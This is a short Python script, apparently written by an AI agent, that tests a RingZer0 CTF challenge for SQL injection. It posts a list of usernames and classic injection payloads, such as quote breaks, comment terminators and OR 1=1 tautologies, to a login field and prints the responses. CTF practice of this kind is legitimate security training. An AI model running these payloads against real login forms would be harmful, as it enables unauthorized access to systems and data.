#!/usr/bin/env python3
import html
import re
import sys
from http.cookiejar import CookieJar
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = "http://challenges.ringzer0ctf.com:10002/"


def post(opener, username):
    data = urlencode({"username": username}).encode()
    req = Request(
        BASE,
        data=data,
        headers={
            "User-Agent": "ctf-sqli/attempt-codex-01",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    with opener.open(req, timeout=10) as resp:
        return resp.read().decode("utf-8", "replace")


def visible(text):
    text = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", " ", text)
    text = re.sub(r"(?s)<[^>]+>", " ", text)
    text = html.unescape(text)
    return re.sub(r"\s+", " ", text).strip()


def main():
    opener = build_opener(HTTPCookieProcessor(CookieJar()))
    payloads = [
        "admin",
        "charles",
        "cedrick",
        "'",
        "admin'",
        "admin'-- -",
        "admin' #",
        "admin' or '1'='1",
        "admin' or '1'='2",
        "admin' OR 1=1-- -",
        "admin' OR 1=2-- -",
        "admin') OR 1=1-- -",
        "admin\" OR 1=1-- -",
        "admin\\",
    ]
    for payload in payloads:
        try:
            text = post(opener, payload)
        except Exception as exc:
            print(f"PAYLOAD {payload!r} ERROR {exc}")
            continue
        print("=" * 80)
        print(f"PAYLOAD {payload!r} LEN {len(text)}")
        print(visible(text)[:2000])


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        raise
